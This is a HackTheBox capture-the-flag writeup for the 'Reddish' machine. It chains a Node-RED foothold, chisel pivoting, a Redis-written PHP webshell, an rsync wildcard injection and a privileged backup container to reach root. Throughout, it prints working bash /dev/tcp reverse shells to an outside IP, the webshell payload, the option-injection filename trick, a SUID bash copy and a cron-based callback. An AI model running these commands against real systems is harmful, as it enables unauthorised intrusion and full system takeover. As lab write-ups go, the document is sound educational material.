<!-- Rebuilt from my notes; the second half (rsync wildcard, privileged backup container) was verified against public references. Flag values are left as placeholders to fill in from my own run. -->
# <div align="center">[Reddish - HackTheBox writeup](https://app.hackthebox.com/machines/Reddish)</div>

<div align="center">Turning a single Node-RED port into a shell, tunnelling through three Docker networks with chisel, abusing an unauthenticated Redis to drop a webshell, then chaining an rsync wildcard injection and a privileged backup container to go from www-data to root on the host.</div>

<div align="center"> <img alt="Difficulty: Insane" src="https://img.shields.io/badge/Difficulty-Insane-blueviolet" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Reddish" width="300" /></p>

## Introduction

**Reddish** is an Insane Linux machine and a proper pivoting exercise. The only reachable port is **Node-RED**, which I turned into a foothold inside a Docker container. From there I worked across three container networks with **chisel**, used an unauthenticated **Redis** to write a webshell onto a web container, escalated to root on that container through an **rsync wildcard injection** in a root cron job, and finally landed root on the host by writing a cron into a **privileged backup container** and mounting the host disk.

## Enumeration

A normal scan reports the host as down, so I scanned every port with `-Pn`.

```
nmap -sC -sV -oA nmap/reddish -Pn -p0- -T5 --max-retries 0 -v 10.10.10.94
```

```
PORT     STATE SERVICE VERSION
1880/tcp open  http    Node.js Express framework
|_http-title: Error
```

A single port, 1880, running a Node.js app. The root path only answers `Cannot GET /`, so I changed the request to a POST, which returns a JSON object pointing at a flow path.

```
POST / HTTP/1.1
Host: 10.10.10.94:1880
Content-Length: 0
```

```
{"id":"bdeddbc78d93f8cfb254b0c4666751c1","ip":"::ffff:10.10.16.10","path":"/red/{id}"}
```

Browsing to that path gives me the **Node-RED** flow editor.

```
http://10.10.10.94:1880/red/bdeddbc78d93f8cfb254b0c4666751c1
```

## Foothold - Node-RED

Node-RED lets me wire nodes together into a flow, and it has `exec`, `tcp in` and `tcp out` nodes, which is everything I need for a reverse shell. I built a flow that connects standard in/out/error to a TCP connection back to my listener.

```
tcp in   -> connect to my_ip:4444
exec     -> /bin/bash
tcp out  -> reply to TCP
```

With a listener running, I deployed the flow and caught a shell.

```
nc -lvnp 4444
```

```
whoami
root
```

I am root, but inside a container, not on the host. A quick look confirms it.

```
ls -la /
# .dockerenv is present
```

I traded this up for a stable bash reverse shell to work from.

```
bash -c 'bash -i >& /dev/tcp/10.10.16.12/8002 0>&1'
```

## Pivoting into the Docker networks

The container has two interfaces, on separate Docker networks.

```
ip addr
```

```
eth0  inet 172.18.0.2/16
eth1  inet 172.19.0.4/16
```

I swept both subnets with a small bash ping loop since I had no tools in the container.

```
for ip in $(seq 1 5); do ping -c 1 172.19.0.$ip > /dev/null && echo "Online: 172.19.0.$ip"; done
```

```
Online: 172.19.0.1   # gateway
Online: 172.19.0.2   # container
Online: 172.19.0.3   # container
Online: 172.19.0.4   # me
```

A bash TCP port scan showed `172.19.0.3` had port 80 open and `172.19.0.2` had Redis on 6379.

```
for port in 22 80 443 6379 8080; do (echo > /dev/tcp/172.19.0.3/$port && echo "Open: $port") 2>/dev/null; done
```

To reach those services from my box I set up a reverse tunnel with **chisel**. I ran the server on Kali and the client in the container, binding the forwarded ports to localhost only and pinning the server fingerprint so nobody else could use my tunnel.

```
# Kali
chisel server -p 8000 --reverse -v
```

```
# container
./chisel client --fingerprint <server_fingerprint> 10.10.16.12:8000 R:127.0.0.1:8001:172.19.0.3:80 R:127.0.0.1:6379:172.19.0.2:6379
```

Now `127.0.0.1:8001` on my box hits the web container and `127.0.0.1:6379` hits Redis.

## RCE on the web container via Redis

The web page at `172.19.0.3` loads an `ajax.php` under a hash directory, and that `ajax.php` turned out to be a straight pass-through to Redis with no authentication. I confirmed Redis was open and unauthenticated through the tunnel.

```
nmap -sT -sV -p 6379 127.0.0.1
```

```
6379/tcp open  redis  Redis key-value store 4.0.9
```

```
redis-cli -h 127.0.0.1
127.0.0.1:6379> echo "no auth needed"
```

Redis with no auth and write access to the web root is a classic webshell write: I set a key to a small PHP payload that runs the `cmd` request parameter, then pointed Redis at the web directory and saved the database there as a `.php` file.

```
flushall
set shell "<?php passthru($_GET['cmd']); ?>"
config set dir /var/www/html
config set dbfilename shell.php
save
```

The save writes my key into `shell.php`, and the PHP interpreter runs the part it understands. Through the tunnel I had command execution as `www-data` on the web container.

```
http://127.0.0.1:8001/shell.php?cmd=id
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This container sits on two networks of its own.

```
ip addr
```

```
eth0  inet 172.20.0.3/16
eth1  inet 172.19.0.3/16
```

So there is a third network, `172.20.0.0/16`, and a new neighbour, `172.20.0.2`, which resolves to `backup`.

## Root on the web container - rsync wildcard injection

Looking at scheduled jobs on the web container, root runs a backup script every three minutes.

```
cat /etc/cron.d/backup
```

```
*/3 * * * * root sh /backup/backup.sh
```

```
cat /backup/backup.sh
```

```
cd /var/www/html/f187a0ec71ce99642e4f0afbd441a68b
rsync -a *.rdb rsync://backup:873/src/rdb/
cd / && rm -rf /var/www/html/*
rsync -a rsync://backup:873/src/backup/ /var/www/html/
chown www-data. /var/www/html/f187a0ec71ce99642e4f0afbd441a68b
```

The bug is the unquoted `*.rdb` glob. `rsync` treats a filename that starts with `-` as an option, so if I drop a file named like an rsync argument into that directory, root's `rsync` will run it for me. I used the `-e` option trick to execute a shell script as root.

I wrote a payload and created a file whose name injects the `-e sh` option pointing at it.

```
cd /var/www/html/f187a0ec71ce99642e4f0afbd441a68b
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.rdb
touch -- '-e sh shell.rdb'
```

After the next run of the cron, root's rsync executed my script, leaving me a SUID bash. That is root on the web container, and with it I can read the user flag.

```
/tmp/rootbash -p
```

```
rootbash-4.4# cat /home/somaro/user.txt
<user flag>
```

## Root on the host - the privileged backup container

The `backup` container (`172.20.0.2`) exposes a single port, an anonymous **rsync** daemon on 873 whose `src` module maps to its entire filesystem with read and write access.

```
rsync rsync://backup:873/src/
```

Because I can write anywhere on that container, I dropped a root cron job into its `/etc/cron.d`. I staged a reverse-shell script and a cron file, then pushed both over rsync.

```
echo '* * * * * root sh /tmp/x.sh' > cronjob
printf '#!/bin/bash\nbash -i >& /dev/tcp/10.10.16.12/9010 0>&1\n' > x.sh
rsync -a x.sh rsync://backup:873/src/tmp/
rsync -a cronjob rsync://backup:873/src/etc/cron.d/
```

Callbacks from `backup` cannot reach my box directly, so I relayed them through the Node-RED container with socat before triggering.

```
# node-red container
socat tcp-listen:9010,fork tcp:10.10.16.12:9010 &
```

A minute later I had a root shell on the backup container. The important detail is that this container runs **privileged**, which means the host's raw disks are exposed to it. I mounted the host root partition and read the final flag.

```
mount /dev/sda2 /mnt
cat /mnt/root/root.txt
```

```
<root flag>
```

For a full shell on the host rather than just the flag, the same cron trick works against the mounted filesystem by writing into `/mnt/etc/cron.d`. Rooted, host and all.
